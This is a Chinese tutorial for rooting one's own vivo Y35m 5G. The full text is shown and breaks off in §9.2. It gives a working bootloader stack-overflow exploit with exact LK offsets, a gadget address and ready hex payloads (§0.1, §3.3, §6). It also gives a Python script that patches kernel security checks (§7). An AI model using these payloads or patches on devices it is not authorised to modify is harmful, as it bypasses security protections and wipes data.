# vivo Y35m 5G（V2230A / PD2230K，13.0.23.18.W10）解锁 BL + Magisk Root 完整教程

> **状态：已实弹成功（2026-12-20）。** 最终验证：
> `su -c id` → `uid=0(root) gid=0(root) ... context=u:r:magisk:s0`；
> `su -v` → `31.1:MAGISKSU`；`/debug_ramdisk/magisk -v` → `31.1:MAGISK:R`；
> `ro.boot.verifiedbootstate=orange`、`ro.boot.flash.locked=0`。
>
> **本文只对应这一个固件基线**：`PD2230_A_13.0.23.18.W10.V000L1` /
> incremental `eng.compil.20261112.104905` /
> LK 构建戳 `k6833v1_64_k419-526aecb1-20261111154944-20261112105532`。
> 它与旧文档 `.13` 的 LK 地址、boot 内核偏移**都不一样**，不能混用（见 §16）。
>
> 工具路线：第二台 Android 手机（OTG）+ `VivoFire-2.0.apk` + Magisk v31.1，全程无需电脑。
> **特别说明：`VivoFire` 不是网上现成软件、也不是应用商店里的 App，是本文作者为本机 raw fastboot 协议自研的私有工具，网上搜不到也没有公开下载地址。** 本文 §14 给出重编命令、§19 附完整源码；随本文附带可运行的 `VivoFire-2.0.apk`。没有它时，解锁可用 §15 的 `fb_fire.py`，但刷 boot 必须实现 §0.5 的 raw 协议或自编译 VivoFire。
> 适用读者：有基本命令行概念、能照着步骤做的人；所有关键数值都给了校验门，任何一步对不上就停下。

---

## 目录

- [0. 原理详解](#0-原理详解)
- [1. 阅读前须知与术语](#1-阅读前须知与术语)
- [2. 目标设备与固件基线](#2-目标设备与固件基线)
- [3. 关键参数速查表](#3-关键参数速查表)
- [4. 工具与环境准备](#4-工具与环境准备)
- [5. 获取与校验官方 OTA（解出 lk.img / boot.img）](#5-获取与校验官方-ota解出-lkimg--bootimg)
- [6. 第一阶段：解锁 BL（会清空数据）](#6-第一阶段解锁-bl会清空数据)
- [7. 第二阶段：内核 7 字节补丁](#7-第二阶段内核-7-字节补丁)
- [8. 第三阶段：Magisk v31.1 修补](#8-第三阶段magisk-v311-修补)
- [9. 第四阶段：进入 fastboot](#9-第四阶段进入-fastboot)
- [10. 第五阶段：VivoFire 2.0 刷入 boot](#10-第五阶段vivofire-20-刷入-boot)
- [11. 第六阶段：验证 root 与授权](#11-第六阶段验证-root-与授权)
- [12. 常见问题 / 排错表](#12-常见问题--排错表)
- [13. 附录 A：LK 逆向方法与脚本](#13-附录-alk-逆向方法与脚本)
- [14. 附录 B：VivoFire 2.0 重编/签名](#14-附录-bvivofire-20-重编签名)
- [15. 附录 C：PC / Termux 的 pyusb 备用发送器](#15-附录-cpc--termux-的-pyusb-备用发送器)
- [16. 附录 D：与旧 .13 文档差异](#16-附录-d与旧-13-文档差异)
- [17. 附录 E：产物与校验和留档](#17-附录-e产物与校验和留档)
- [18. 风险与注意](#18-风险与注意)
- [19. 附录 F：VivoFire 2.0 完整源码（自研，非公开）](#19-附录-fvivofire-20-完整源码自研非公开)

---

## 0. 原理详解

### 0.1 解锁原理（LK 栈溢出）

vivo 锁定态的 fastboot 并不是“什么都不能做”：LK 里注册了一批命令，其中
`oem getinfo` 在锁定态仍可达。它的 handler（本 build file `0x2dfac`）把命令串里
前缀之后的数据用 `strcpy` 拷进栈上缓冲区，没有长度检查。

从匹配的 `lk.img` 逆向得到：

- handler：file `0x2dfac`，VA `0x4822ddac`（Thumb 入口 `0x4822ddad`）
- 命令前缀：`"oem getinfo  "`（11 字节命令名 + 2 个空格，共 13 字节）
- `strcpy`：file `0x3a820`，调用点 `0x2e112`
- `dst = sp + 0x18`，`src = 命令缓冲 + 13`
- 从 `dst` 到 saved LR 的偏移：**44 字节**
- 回归地址可被覆盖成 LK 内现成 gadget：

```
file 0x71444:  movs r0,#3        ; lock_state = 3 (unlocked)
               bl   0x246c4      ; thunk -> 0x71268：写 seccfg+0xc 并落盘
```

该 gadget VA 为 `0x48271244`，Thumb 入口 `0x48271245`，小端字节为 `45 12 27 48`。

栈布局（`push {r4,r5,lr}` 之后开栈；以下为相对 `dst = sp+0x18` 的偏移）：

```
dst + 0x00 .. 0x2B   缓冲区前 44 字节
dst + 0x2C (44)      saved LR   ← 被 gadget 指针覆盖
dst + 0x30 (48)      （payload 尾部 AAA）
```

> 说明：saved r4 在 `dst+36`、saved r5 在 `dst+40`（按 push 保存顺序）。
> Ctrl35 对照用 35 个 A + NUL 写到 `dst+35`，刚好停在 saved r4 之前，因此不会破坏返回地址。

**为什么需要裸包**：LK 的 fastboot 收包是“读原始字节到 64 字节命令缓冲，直接当命令串处理”，
**不会**先读标准 fastboot 的 8 字节 ASCII 十六进制长度头。标准 `fastboot` CLI/平台工具发的
`00100000....` 长度头会占掉额度、并让命令匹配失败。因此必须用 VivoFire 的原始 bulk 写入。

### 0.2 为什么解锁会清空数据

LK 把锁状态写入 `seccfg` 时，会按安全策略清空 userdata（防止旧锁下数据被未授权访问），
所以 FIRE 成功后，设备会要求恢复出厂/清数据，重启后 `/data`、`/sdcard` 都是新的。
**这是预期行为，不是刷坏了。**

### 0.3 内核为什么必须改 7 字节

vivo 在 4.19 内核里加了两类检查：

1. **反 su**：exec 的 basename 正好是 `su` 时拒绝（返回 `Operation not permitted`）。
   本 build 有两处（两条代码路径），各改 2 字节（共 4 字节），把首字符比较的
   `'s'(0x73)` 立即数改成 `'7'(0x37)`，让 `"su"` 判定永不成立。
2. **do_mount_check**：把挂载路径 `/system` 的混淆串识别出来并拒绝挂载。
   本 build 改 3 字节，把混淆串从 `'/system'` 改成 `'/syswxl'`，让它认不出 `/system`。

合计 **2 + 2 + 3 = 7 字节**。

为什么这处挂载检查是“命门”：Magisk 2SI（二阶段 init）流程最后一步是
`mount_overlay("/")`，把打好补丁的 `init.rc` 顶到 `/system/etc/init/`；
内核的 `do_mount_check` 一拦，root 注入的最后一步就失败，现象是：
能开机、ramdisk 显示“是”、Magisk 显示“未安装”、`pidof magiskd` 为空。

### 0.4 Magisk 修补做了什么

Magisk 修补 boot 的 **ramdisk**（不改 kernel）：把 `magiskinit` 放进 ramdisk 顶替 `/init`，
并写入 Magisk 的启动脚本。内核里那 7 字节补丁没打全时，Magisk 无法完成最后挂载；
打全后，第二阶段触发 `post-fs-data`，启动 `magiskd`，`su` 就能用了。

### 0.5 刷 boot 的 raw fastboot 协议

VivoFire 2.0 实现的序列：

```
Host (第二台手机)                         vivo LK (fastboot)
  |  bulk OUT "download:06000000"  --->  |
  |  <---  bulk IN "DATA06000000"        |  确认 96MB 下载
  |  bulk OUT 100663296 字节镜像（16KB 块）|
  |  <---  bulk IN "OKAY"                |  download 完成
  |  bulk OUT "flash:boot"        --->  |
  |  <---  bulk IN "OKAY"                |  写入 boot 成功
  |  bulk OUT "reboot"            --->  |  重启进系统
```

大小换算：boot 镜像 `100,663,296 = 0x06000000` 字节。

---

## 1. 阅读前须知与术语

| 术语 | 含义 |
|---|---|
| LK | Little Kernel，MTK 平台的 bootloader（fastboot 模式运行的程序） |
| seccfg | LK 的“锁状态”持久化配置分区/结构 |
| fastboot | 这里的 fastboot 模式（LK 内），USB 枚举为 `0e8d:201c` |
| VA | 虚拟地址；LK `VA = 0x48200000 + (file_off − 0x200)` |
| Thumb | ARM Thumb 指令集；函数地址最低位 1 表示 Thumb 入口 |
| boot.img | Android boot 镜像，本文为 header v2、page 2048，含 kernel(gzip)+ramdisk+dtb |
| ramdisk | boot 里的初始根文件系统（Magisk 改的是这里） |
| 2SI | Magisk 二阶段 init 注入机制 |
| do_mount_check | vivo 内核里拦截 `/system` 挂载的检查 |
| OTA 整包 | 官方整机升级包，本文镜像来源 |

**阅读建议**：先看 §2、§3，确认手里的固件/哈希是否一致；不一致就不要往后做。
第一次做建议按 §5 → §6 → §7 → §8 → §9 → §10 → §11 顺序，不要跳步。

---

## 2. 目标设备与固件基线

### 2.1 设备

| 项 | 值 |
|---|---|
| 机型 | vivo Y35m 5G，型号 `V2230A`，device `PD2230` |
| 平台 / SoC | MediaTek `MT6833V/ZA`，board `k6833v1_64_k419` |
| Android / SDK | 13 / 33 |
| 内核 | `4.19.191+` |
| 系统版本 | `PD2230_A_13.0.23.18.W10.V000L1` |
| incremental | `eng.compil.20261112.104905` |
| 安全补丁 | `2025-07-01` |
| OEM 名 | `PD2230K_CN-ZH_FULL_SC_NULL` |
| LK 构建戳 | `k6833v1_64_k419-526aecb1-20261111154944-20261112105532` |
| 加密 | FBE（file-based encryption） |

> 注意：本机显示版本是 `PD2230_A_...`，OEM 是 `PD2230K_...`；与旧文档的
> `PD2230C_...` 不同。必须逐项对齐，不能只看“13.0.23”。

### 2.2 官方 OTA 整包

| 项 | 值 |
|---|---|
| 文件名 | `2026111215521177c11c7418e0c870286e232e4ff5cab4.zip` |
| 大小 | 5,182,055,017 字节 |
| SHA256 | `64c8aea02fcc102018d5a56f987fc2676a1b75358b4eae7161be3725e38d2966` |
| URL | `https://sysupdxdl.vivo.com.cn/upgrade/oem/files/2026111215521177c11c7418e0c870286e232e4ff5cab4.zip` |

从该整包解出的关键文件：

| 文件 | 大小 | 哈希 / 说明 |
|---|---|---|
| `lk.img` | 4,774,432 | md5 `357906b3f3ca24c6f8414067fe8847b8` |
| `boot.img` | 100,663,296 | md5 `eb48dedbf08a47efe062b5a474b6c4d3`；header v2，page 2048 |
| `kernel.dec`（boot 内 gzip 解压） | 35,573,760 | sha1 `7d9029643835ffa34b24882b7f5c9b407ac0d520` |
| boot `kernel_size`（gzip 长度） | 14,884,322 | 原厂 |
| boot `ramdisk_size` | 1,205,361 | 原厂 |

### 2.3 基线校验（做任何操作前）

在 vivo 上（系统或 root 后）查看：

```bash
getprop ro.product.model
# V2230A
getprop ro.product.device
# PD2230
getprop ro.build.display.id
# PD2230_A_13.0.23.18.W10.V000L1
getprop ro.build.version.incremental
# eng.compil.20261112.104905
getprop ro.vivo.oem.name
# PD2230K_CN-ZH_FULL_SC_NULL
getprop ro.build.version.security_patch
# 2025-07-01
uname -r
# 4.19.191+
```

在放镜像的机器上校验文件：

```bash
md5sum lk.img
# 357906b3f3ca24c6f8414067fe8847b8
md5sum boot.img
# eb48dedbf08a47efe062b5a474b6c4d3
sha1sum kernel.dec
# 7d9029643835ffa34b24882b7f5c9b407ac0d520
```

任何一项不匹配 → **停止**，说明镜像或设备版本不同源，本文所有偏移作废。

---

## 3. 关键参数速查表

### 3.1 LK 参数（file offset → VA = `0x48200000 + (file_off − 0x200)`）

| 用途 | 文件偏移 | VA / 值 | 备注 |
|---|---|---|---|
| 链接基址 | — | `0x48200000` | payload 从 file `0x200` 起映射 |
| `oem getinfo` 字符串 | `0xa1234` | — | 命令注册处 `0x2c8cc`，flags (1,0) |
| 注册表项 | `0x467624` | `0x4822ddad`（Thumb） | 指向 handler file `0x2dfac` |
| **漏洞 handler** | `0x2dfac` | `0x4822ddac`（Thumb `0x4822ddad`） | `push {r4,r5,lr}` + `sub sp,#0x3c` |
| `strcpy` | `0x3a820` | `0x4823a820` | 无边界字节循环 |
| `strcpy` 调用点 | `0x2e112` | `0x4822e112` | `dst = sp+0x18`，`src = cmd+13` |
| 栈缓冲 → saved LR | — | **44 字节** | 从 `dst` 起算 |
| **解锁 gadget** | `0x71444` | `0x48271244`（Thumb `0x48271245`） | `movs r0,#3; bl 0x246c4` |
| `0x246c4` thunk | `0x246c4` | → `0x71268` | 写 `seccfg+0xc` 并落盘 |
| lock_state | — | `3` = unlocked | 本机 FIRE 写入值 3 后解锁生效 |
| LK 构建戳 | — | `k6833v1_64_k419-526aecb1-20261111154944-20261112105532` | 必须匹配 |

**Thumb gadget 指针**：`0x48271245` → 小端字节 `45 12 27 48`。

### 3.2 USB / fastboot 协议

| 项 | 值 |
|---|---|
| VID:PID | `0x0e8d:0x201c` |
| interface 0 | class `ff` / subclass `42` / protocol `03` |
| 端点 | OUT `0x01`，IN `0x81`，wMaxPacketSize 512（bulk） |
| 收命令 | 裸 ASCII，**无 8 字节长度头**；单包上限 64 字节 |
| 命令缓冲 | 64 字节（RAM） |
| 刷 boot 序列 | `download:06000000` → `DATA06000000` → 裸 96MB → `OKAY` → `flash:boot` → `OKAY` → `reboot` |

常用 raw 命令（VivoFire 里直接发送）：

- `getvar:unlocked` → 查看解锁状态
- `getvar:secure` → 查看安全启动状态
- `getvar:max-download-size` → 查看最大下载长度（可选）
- `oem getinfo  ...` → 本文的解锁/对照命令

### 3.3 解锁 payload（十六进制对照表）

**Ctrl35 对照（48 字节，无损验证）**

```
6f656d20676574696e666f20204141414141414141414141414141414141414141414141414141414141414141414141
```

- 结构：`"oem getinfo  "`（13B）+ 35 个 `A`（`0x41`）= 48B
- `strcpy` 从 cmd+13 拷贝，35 个 A + 结尾 `\0` 写到 `dst+35`，停在 saved r4 前
- 期望：LK 返回一条 IN 响应（如 `INFO...`/`UNKNOW`），**不断线、不重启**

**FIRE（64 字节，解锁）**

```
6f656d20676574696e666f2020414141414141414141414141414141414141414141414141414141414141414141414141414141414141414145122748414141
```

- 结构：`"oem getinfo  "`（13B）+ 44 个 `A` + `45 12 27 48` + `AAA` = 64B
- `strcpy` 写入：`dst+0..43`=A；`dst+44..47`=gadget 指针；`dst+48..50`=AAA
- 期望：OUT 64 后设备复位/断线；随后屏幕提示清数据/恢复出厂

---

## 4. 工具与环境准备

### 4.1 第二台手机（Host）要求

- Android 10+（`minSdk 29`），支持 **USB Host（OTG）**
- 有一根能传数据的 OTG 线/转接头（只能充电的线不行）
- 本文实测：红米手机，Android 版本足够，OTG 正常
- 需要安装 **VivoFire-2.0.apk**（自研工具，不是网上/应用商店可下载的软件；见 §4.2 与 §19）

### 4.2 `VivoFire-2.0.apk`（自研工具，非公开软件）

> **VivoFire 是本文作者自己写的**：它不是网上现成软件，应用商店也搜不到。它针对本机 `.18` raw fastboot 协议实现解锁 payload 与 boot 刷写；随本文附带的 `VivoFire-2.0.apk` 可直接装到第二台手机，如果需要自行检查/重编，完整源码见 §19，编译命令见 §14。

| 项 | 值 |
|---|---|
| 文件名 | `VivoFire-2.0.apk` |
| 大小 | 25,003 字节 |
| 包名 | `com.dsh.vivofire` |
| minSdk / target | 29 / 35 |
| 签名 | keystore `build/keystore.jks`，alias `vivofire`，密码 `android` |
| 证书 SHA-256 | `4804c6c8e83289345b1e797b15e33c2a6fae1bb4ecd22d01084fc942a4da3fb7` |
| 证书 SHA-1 | `9772e7f41723cb64443ea78f6b6f034e85e92dbe` |
| 证书 DN | `CN=VivoFire` |

界面与按钮：

- 顶部状态：USB 设备列表、是否找到 `0e8d:201c`、interface/endpoint 信息
- 第一排：`刷新`、`Ctrl35`、`FIRE 解锁`
- 第二排：`getvar:unlocked`、`getvar:secure`、`max-dl-size`
- 文件区：`① 选择 boot 镜像`、`② 刷入 boot 并重启`
- 日志区：显示每条命令、字节数、设备返回、进度
- 自定义 Hex 编辑框：发送任意原始 payload（调试用）

> `VivoFire-2.0.apk` 是旧 `VivoFire.apk`（v1）的同签名更新：v1 只有解锁/hex；
> v2 增加了「选 boot 镜像并 raw 刷入并重启」。如果第二台手机装过 v1，直接覆盖安装即可；
> 若提示签名不一致，先卸载旧版再安装（但旧版通常由同一 keystore 签名）。

### 4.3 `Magisk-v31.1.apk`

| 项 | 值 |
|---|---|
| 文件大小 | 10,679,283 字节 |
| SHA256 | `89cefac0a318afa39fb3880c45c87b036c05bc1ebf02a7a715b7f8d7c26ac6e7` |
| 包名 | `com.topjohnwu.magisk` |

需要装在 **vivo（目标机）** 上用于修补 boot。

### 4.4 电脑 / Python 环境（仅用于打补丁/校验）

- 任意 Python 3（3.8+，Linux/Android Termux/Windows 均可）
- 需要 `gzip`、`struct`、`hashlib`（标准库，无需 pip 安装）
- 可选：`adb`（用于无线调试重启进 fastboot）、`unzip`/解压工具（解 OTA）
- 若要重编 APK（可选）：Linux/Android 上的 JDK 21 + `android.jar` + `d8.jar` + `apksigner.jar`（见附录 B）

### 4.5 备份与空间

- **备份**：解锁会清空 `/data` 和 `/sdcard`。把照片、聊天记录、下载、工作区等先拷到
  第二台手机/电脑/云端。
- **空间**：OTA 整包 5.18GB；解出的 boot/lk 约 105MB；Magisk 修补镜像约 100MB；
  建议预留 ≥10GB 空闲空间（视是否保留 OTA 包而定）。
- 保留原厂 `boot.img`/`lk.img`、修补后镜像，刷机失败时可恢复。

---

## 5. 获取与校验官方 OTA（解出 lk.img / boot.img）

> 本节说明镜像来源。手里已有匹配的 `lk.img`/`boot.img` 且哈希对得上，可以跳过本节。

### 5.1 下载 OTA

从 vivo 官方 OTA 服务器下载（URL 见 §2.2）。文件约 5.18GB，网络不稳定时建议用支持断点续传的下载器
（如 Python `urllib`/`requests` 的 Range 续传、aria2、浏览器断点续传等）。
下载完必须校验 SHA256：

```bash
sha256sum 2026111215521177c11c7418e0c870286e232e4ff5cab4.zip
# 64c8aea02fcc102018d5a56f987fc2676a1b75358b4eae7161be3725e38d2966
```

不一致不要使用（可能是下坏了或服务器给了另一版本）。

### 5.2 解出 `lk.img` / `boot.img`

Vivo 整包可能包含多个分区镜像和封装（不同整包封装可能不同）。本文依赖的结果是：

```
lk.img   md5 357906b3f3ca24c6f8414067fe8847b8   size 4774432
boot.img md5 eb48dedbf08a47efe062b5a474b6c4d3   size 100663296
```

可用 `unzip -l`（若是 zip 封装）/ Python `zipfile` / 对应解包工具找到并解出。解出后核对：

```bash
md5sum lk.img boot.img
```

### 5.3 解出 kernel（用于核对与打补丁）

`boot.img` header v2、page 2048：

- `kernel_size` 位于 header offset 8（`<I`）
- `ramdisk_size` 位于 header offset 16（`<I`）
- `page_size` 位于 header offset 36（`<I`）
- `header_version` 位于 header offset 40（`<I`）
- kernel gzip 数据从 `data[page : page + kernel_size]` 开始

用 Python 校验：

```python
import gzip, struct, hashlib
d = open("boot.img", "rb").read()
page = struct.unpack_from("<I", d, 36)[0]
ks   = struct.unpack_from("<I", d, 8)[0]
rs   = struct.unpack_from("<I", d, 16)[0]
k    = gzip.decompress(d[page:page+ks])
print("page", page, "kernel_size", ks, "ramdisk_size", rs)
print("kernel sha1", hashlib.sha1(k).hexdigest())
# 期望：page 2048 kernel_size 14884322 ramdisk_size 1205361
# kernel sha1 7d9029643835ffa34b24882b7f5c9b407ac0d520
```

### 5.4 基线门

以下全部满足才继续：

1. 系统 `ro.build.display.id` = `PD2230_A_13.0.23.18.W10.V000L1`
2. incremental = `eng.compil.20261112.104905`
3. `lk.img` md5 = `357906b3f3ca24c6f8414067fe8847b8`
4. `boot.img` md5 = `eb48dedbf08a47efe062b5a474b6c4d3`
5. LK 构建戳 = `k6833v1_64_k419-526aecb1-20261111154944-20261112105532`

---

## 6. 第一阶段：解锁 BL（会清空数据）

> 需要：目标 vivo 在 fastboot；第二台手机已安装 VivoFire 2.0；OTG 线。
> 解锁不需要 root，也不会用到 `VivoFire-2.0` 的「刷入 boot」按钮。

### 6.1 让 vivo 进入 fastboot

**方法 A（按键，最通用）**

1. 关机。
2. 按住 **音量下键 + 电源键**，直到出现 fastboot/启动菜单界面（屏幕有 FASTBOOT MODE 字样）。
3. 用音量键/电源键选择 fastboot（若出现菜单）；本文按 fastboot 模式操作。

**方法 B（ADB）**

在能连到手机的电脑/第二台手机/本机 shell（有 adb）执行：

```bash
adb reboot bootloader
```

执行后 adb 断开是正常的，等手机进入 fastboot。无线 ADB 的详细配对话术见 §9.2。

### 6.2 连接 OTG 并打开 VivoFire

1. 用 OTG 线把第二台手机（Host）连到 vivo。
2. 在第二台手机打开 VivoFire 2.0（图标位置/启动问题见 §10.1）。
3. 点「刷新」。

**门 1（设备枚举）**：

```
USB 设备数: 1
找到目标 0e8d:201c，权限=有
interface0: class=255 subclass=66 protocol=3 endpoints=2
  ep 0x01 dir=OUT type=2 max=512
  ep 0x81 dir=IN type=2 max=512
```

若看不到设备：

- 确认 vivo 真的是 fastboot（不是 Android 系统或 recovery）
- 换一条能传数据的 OTG 线/转接头
- 重新插拔后点刷新
- 首次点发送时还要允许 USB 权限弹窗

### 6.3 Ctrl35 无损对照（强烈建议先做）

点「Ctrl35」按钮，payload 为 §3.3 的 48 字节。

**门 2（对照通过）**：

- 日志出现 `OUT 48 / 48 bytes`
- 收到一条 IN 响应（设备回 `INFO...`/`UNKNOW` 等）
- 设备**不断线、不重启**

若设备断线/重启：立即停止，不要点 FIRE。说明基线或偏移不对（例如刷了不同版本）。

> 为什么是 35 个 A：`strcpy` 从 cmd+13 开始拷贝，35 A + NUL 写到 `dst+35`，
> 刚好不碰 `dst+36` 的 saved r4，所以是无副作用探测。

### 6.4 FIRE 解锁

点「FIRE 解锁」按钮，payload 为 §3.3 的 64 字节。

**门 3**：

- 日志 `OUT 64 / 64 bytes`
- 随后 USB 断线或设备复位（正常；gadget 的 `bl` 内已把 lock_state=3 写盘）

vivo 屏幕可能显示“机器异常/需要恢复出厂/清除数据”等提示（不同固件文案可能不同）：

- 按屏幕提示确认清除 `/data`（恢复出厂）并重启
- 这一步就是正常解锁流程；等待第一次开机完成（1-3 分钟）

### 6.5 解锁后验证

进入 Android 后：

```bash
getprop ro.boot.verifiedbootstate
# orange
getprop ro.boot.flash.locked
# 0
getprop ro.boot.vbmeta.device_state
# unlocked
```

也可以再进 fastboot，用 VivoFire 的 `getvar:unlocked` / `getvar:secure`：

- `getvar:unlocked` → 应返回 `unlocked` / `yes`
- `getvar:secure` → 应返回 `no`

### 6.6 解锁失败/异常处理

| 现象 | 原因 | 处理 |
|---|---|---|
| 刷新找不到 `0e8d:201c` | 不在 fastboot / OTG 线不支持数据 / 未授权 | 重进 fastboot、换线、重新插拔并在弹窗允许 USB |
| Ctrl35 导致断线/重启 | 基线不同，偏移错 | 停止，核对 `lk.img` md5 与版本 |
| FIRE 无反应 | 用了旧文档 gadget 地址（`63 f5 26 48`） | 本 build 必须是 `45 12 27 48` |
| FIRE 后没清数据/没解锁 | 可能只改了错误偏移或根本没写盘 | 重新进 fastboot 做 Ctrl35/FIRE；核对日志 OUT 是否 64 |
| 解锁后无法开机 | 解锁清数据+首次开机较慢；或镜像/操作异常 | 等几分钟；仍不行用官方 OTA 整包恢复对应版本再重来 |

---

## 7. 第二阶段：内核 7 字节补丁

> 本节在 `boot.img` 所在的任意 Python 3 环境运行；不需要连接手机。

### 7.1 三处补丁总表

内核线性映射：`VA = 0x40080000 + file_off`。

| # | 指令起点（解压内核偏移） | 实际 diff 偏移 | VA | 原字节 | 补丁后 | 含义 |
|---|---|---|---|---|---|---|
| 1（反 su） | `0x5a75ec` | `0x5a75ed..0x5a75ee` | `0x406275ec` | `3f cd 01 71` | `3f dd 00 71` | `cmp w9,#0x73 's'` → `cmp w9,#0x37 '7'` |
| 2（反 su） | `0x5a7680` | `0x5a7681..0x5a7682` | `0x40627680` | `3f cd 01 71` | `3f dd 00 71` | 另一条 su 检查路径，同样改 |
| 3（do_mount_check） | `0x1a5816d`（模式起点） | `0x1a58172..0x1a58174` | `0x41a5816d` | `00 92 CF C2 C9 CD DD DA 00` | `00 92 CF C2 C9 CE C0 DB 00` | 混淆串 `/system` → `/syswxl` |

只改这 7 字节，其他不动；不要动 ramdisk/dtb/vbmeta。

> 说明：vivo 官方 autopatch 工具（`vivo-4.x-kernel-autopatch`，C#/源码）里的规则与此一致；
> 如果使用工具，务必勾上「修补 vivo do_mount_check」（不同工具选项名可能不同），
> 否则会漏掉第 3 处，出现“能开机但无 root”的典型现象。

### 7.2 一键补丁 + 重打包脚本（可复现，实测 md5 一致）

把 `boot.img` 放在当前目录，运行 `python3 patch_boot.py`：

```python
# patch_boot.py — 适用于 vivo Y35m 5G (V2230A/PD2230K) 13.0.23.18.W10
import gzip, struct, hashlib

# (解压 kernel 内偏移, 原字节 hex, 补丁后 hex)
PATCHES = [
    (0x5a75ed, "cd01",   "dd00"),   # 反 su #1 (cmp w9,#0x73 -> #0x37)
    (0x5a7681, "cd01",   "dd00"),   # 反 su #2
    (0x1a58172, "cdddda", "cec0db"), # do_mount_check /system -> /syswxl
]

data = bytearray(open("boot.img", "rb").read())
page = struct.unpack_from("<I", data, 36)[0]   # 2048
ks   = struct.unpack_from("<I", data, 8)[0]    # 原 kernel_size
ram  = struct.unpack_from("<I", data, 16)[0]

kernel = bytearray(gzip.decompress(bytes(data[page:page+ks])))
print("orig kernel sha1 =", hashlib.sha1(kernel).hexdigest())
# 期望 7d9029643835ffa34b24882b7f5c9b407ac0d520

for off, old_hex, new_hex in PATCHES:
    old = bytes.fromhex(old_hex)
    new = bytes.fromhex(new_hex)
    if kernel[off:off+len(old)] != old:
        raise SystemExit(f"mismatch at 0x{off:x}: got {kernel[off:off+len(old)].hex()}")
    kernel[off:off+len(new)] = new

new_kernel = bytes(kernel)
print("new  kernel sha1 =", hashlib.sha1(new_kernel).hexdigest())
# 期望 731be7381ce2f094d5be70616d1939ae1dcc2ca3

gz = gzip.compress(new_kernel, compresslevel=9, mtime=0)
region = ((ks + page - 1) // page) * page    # 14884864
print("gz len =", len(gz), "region =", region)
assert len(gz) <= region, (len(gz), region)

data[page:page+len(gz)] = gz
data[page+len(gz):page+region] = b"\x00" * (region - len(gz))
struct.pack_into("<I", data, 8, len(gz))     # 更新 header kernel_size

open("boot_kernel_patched.img", "wb").write(data)
print("md5 =", hashlib.md5(data).hexdigest())
# 期望 f57d1023a5cbc8a84e4894aa01f78d2b
```

运行后应看到：

```
orig kernel sha1 = 7d9029643835ffa34b24882b7f5c9b407ac0d520
new  kernel sha1 = 731be7381ce2f094d5be70616d1939ae1dcc2ca3
gz len = 14884390 region = 14884864
md5 = f57d1023a5cbc8a84e4894aa01f78d2b
```

> 注意：若你的 zlib 版本不同导致 `gz len` 略有差异（比如 1488438x），只要 ≤ 14884864 且
> header `kernel_size` 同步更新即可；判断内核补丁是否正确以 `new kernel sha1 = 731be738...` 为准。
> 若 `mismatch at ...` 报错，说明 `boot.img` 不是本基线，立刻停。

### 7.3 补丁结果核对表

| 项 | 原厂 `boot.img` | `boot_kernel_patched.img` |
|---|---|---|
| 文件大小 | 100,663,296 | 100,663,296 |
| md5 | `eb48dedbf08a47efe062b5a474b6c4d3` | `f57d1023a5cbc8a84e4894aa01f78d2b` |
| header | v2，page 2048 | v2，page 2048 |
| kernel_size | 14,884,322 | 14,884,390 |
| ramdisk_size | 1,205,361 | 1,205,361（未动） |
| 解压 kernel sha1 | `7d902964...` | `731be7381ce2f094d5be70616d1939ae1dcc2ca3` |
| 差异字节数 | — | 7（见 §7.1） |

### 7.4 可选：diff 验证

```python
import gzip, struct
def kern(p):
    d = open(p, "rb").read()
    page = struct.unpack_from("<I", d, 36)[0]
    ks = struct.unpack_from("<I", d, 8)[0]
    return gzip.decompress(d[page:page+ks])
a, b = kern("boot.img"), kern("boot_kernel_patched.img")
diffs = [i for i in range(len(a)) if a[i] != b[i]]
print("diff count", len(diffs), [hex(i) for i in diffs])
# 期望 7 个：0x5a75ed,0x5a75ee,0x5a7681,0x5a7682,
# 0x1a58172,0x1a58173,0x1a58174
```

---

## 8. 第三阶段：Magisk v31.1 修补

> 在 vivo 手机上操作；手机已经解锁（`flash.locked=0`），系统可正常开机。

### 8.1 安装 Magisk

1. 把 `Magisk-v31.1.apk` 传到 vivo（`/sdcard/Download/`）并安装；允许“安装未知来源应用”。
   - 文件校验：大小 10,679,283；SHA256 `89cefac0...`（见 §4.3）
2. 打开 Magisk。若提示需要额外设置/重启，按提示做（某些机型首次会要求下载/修补）。

### 8.2 修补 boot

1. 把 `boot_kernel_patched.img` 复制到 vivo 的 `/sdcard/Download/`。
2. Magisk 首页 → 「安装」→「**选择并修补一个文件**」。
3. 在文件选择器里进入「下载」，选择 `boot_kernel_patched.img`。
4. 等待修补完成，日志会显示输出路径，通常是：
   `/sdcard/Download/magisk_patched-31100_XXXXX.img`（中间数字是 Magisk 版本，后缀随机）。
5. 回 Magisk 首页或文件管理确认文件存在。

> 常见错误：
> - 选成原厂 `boot.img`（没有 7 字节补丁）→ 能开机但没 root
> - 选成已经修补过的 `magisk_patched` → 可能会二次修补，别这样做；始终从 `boot_kernel_patched.img` 开始
> - 修补失败/存储不足 → 清理空间重试

### 8.3 核对修补镜像

以本次产物 `magisk_patched-31100_OrtoE.img` 为例：

| 项 | 值 |
|---|---|
| 大小 | 100,663,296 字节 |
| md5 | `3275337cc9513b33073c04228d4fe1da` |
| sha256 | `30d27f2a4931599ab7f1442a0f16ce86f1fb32061a648740de38ff276182d2c8` |
| kernel_size | 14,884,390 |
| kernel sha1（解压后） | `731be7381ce2f094d5be70616d1939ae1dcc2ca3` |
| ramdisk_size | 1,107,314（Magisk 修补后） |

验证脚本：

```python
import gzip, struct, hashlib
for p in ["boot_kernel_patched.img", "magisk_patched-31100_OrtoE.img"]:
    d = open(p, "rb").read()
    page = struct.unpack_from("<I", d, 36)[0]
    ks = struct.unpack_from("<I", d, 8)[0]
    rs = struct.unpack_from("<I", d, 16)[0]
    k = gzip.decompress(d[page:page+ks])
    print(p, len(d), "ks", ks, "rs", rs,
          "kernel_sha1", hashlib.sha1(k).hexdigest(),
          "md5", hashlib.md5(d).hexdigest())
```

**硬性门**：两个镜像的 `kernel_sha1` 都必须是 `731be7381ce2f094d5be70616d1939ae1dcc2ca3`。
如果不是，不要刷；回到 §7 重新打补丁和修补。

---

## 9. 第四阶段：进入 fastboot

### 9.1 方法一：按键（推荐，不依赖 adb）

1. 关机。
2. 按住 **音量下键 + 电源键** 直到进入 fastboot/启动菜单。
3. 如果有菜单，用音量键选 fastboot（或 FASTBOOT MODE），电源键确认。

### 9.2 方法二：无线 ADB（本次实弹用过）

适用：手机已开开发者选项 → 无线调试，且你有一台能运行 adb 的机器（电脑/第二台手机/本机 shell）。

步骤：

1. vivo：设置 → 关于手机 → 连点版本号 7 次 → 开发者选项 → 打开「**无线调试**」。
2. 点「**使用配对码配对设备**」；弹出 6 位配对码和 **配对端口**（例如 `192.168.1.166:40453` 或 `34777`）。
